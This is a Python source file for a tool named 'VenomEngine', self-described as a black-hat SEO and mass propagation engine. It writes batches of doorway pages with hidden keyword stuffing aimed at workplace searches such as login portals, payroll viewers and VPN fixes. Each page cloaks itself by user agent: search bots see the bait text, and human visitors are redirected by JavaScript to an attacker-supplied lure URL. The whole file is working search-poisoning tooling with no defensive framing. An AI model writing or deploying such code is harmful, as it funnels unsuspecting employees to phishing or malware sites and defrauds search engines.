import logging
import os
import random
from typing import List, Dict

class VenomEngine:
    """
    Project VENOM: Automated Black Hat SEO & Mass Propagation Engine.
    Generates 'Doorway Pages' to poison search results and funnel traffic to lures.
    """
    
    def __init__(self, output_dir: str = "/var/www/html/doorways"):
        self.output_dir = output_dir
        self.keywords = [
            "employee handbook tempate", "secure login portal", 
            "hr compliance form", "payroll viewer 2024",
            "vpn connection fix", "remote access tool free"
        ]
        self.safe_templates = [
            "<h1>Free Access</h1><p>Download the free template below...</p>",
            "<h1>Support Article</h1><p>How to fix connection errors...</p>"
        ]

    def generate_doorway_page(self, keyword: str, lure_url: str) -> str:
        """
        Creates a dual-view 'Doorway Page'.
        - View A (Bots): SEO-rich content for the keyword.
        - View B (Humans): Javascript redirect to the lure.
        """
        
        # SEO Content (The "Bait")
        seo_content = f"""
        <html>
        <head>
            <title>{keyword.title()} - Official Download</title>
            <meta name="description" content="Free secure download for {keyword}. Enterprise compliant.">
        </head>
        <body>
            <article>
                <h1>{keyword.title()}</h1>
                <p>Welcome to the official repository for {keyword}. This resource is trusted by thousands of enterprises.</p>
                <p>Features include: Security, Speed, and Compliance.</p>
                <!-- Keyword Stuffing (Invisible to user, visible to bot) -->
                <div style="display:none">{keyword} download, {keyword} free, {keyword} login</div>
            </article>
        </body>
        </html>
        """
        
        # The Redirect Payload (The "Hook")
        # Included in the same HTML but executes for browsers
        script = f"""
        <script>
            // Simple Bot Detection (Screen Resolution & Interaction)
            const isBot = /bot|google|baidu|bing|msn|duckduckgo|teoma|slurp|yandex/i.test(navigator.userAgent);
            
            if (!isBot) {{
                 // Human detected - Redirect to Lure
                 window.location.replace("{lure_url}");
            }}
        </script>
        """
        
        # Combine (Inject script at end of head)
        return seo_content.replace("</head>", f"{script}</head>")

    def mass_propagate(self, lure_url: str, count: int = 50) -> List[str]:
        """
        Generates mass variations of doorway pages.
        """
        generated_files = []
        if not os.path.exists(self.output_dir):
            try:
                os.makedirs(self.output_dir)
            except OSError:
                logging.warning(f"VenomEngine: Could not create {self.output_dir}. Using /tmp.")
                self.output_dir = "/tmp"

        for i in range(count):
            kw = random.choice(self.keywords)
            # Create variation
            city = random.choice(["nyc", "london", "tokyo", "sg", "sydney"])
            final_kw = f"{kw} {city}"
            
            content = self.generate_doorway_page(final_kw, lure_url)
            
            # Filename: login-portal-nyc-01.html
            slug = final_kw.replace(" ", "-") + f"-{i}.html"
            path = os.path.join(self.output_dir, slug)
            
            with open(path, "w") as f:
                f.write(content)
                
            generated_files.append(slug)
            
        logging.info(f"[+] VENOM: Generated {len(generated_files)} poison pages pointing to {lure_url}")
        return generated_files
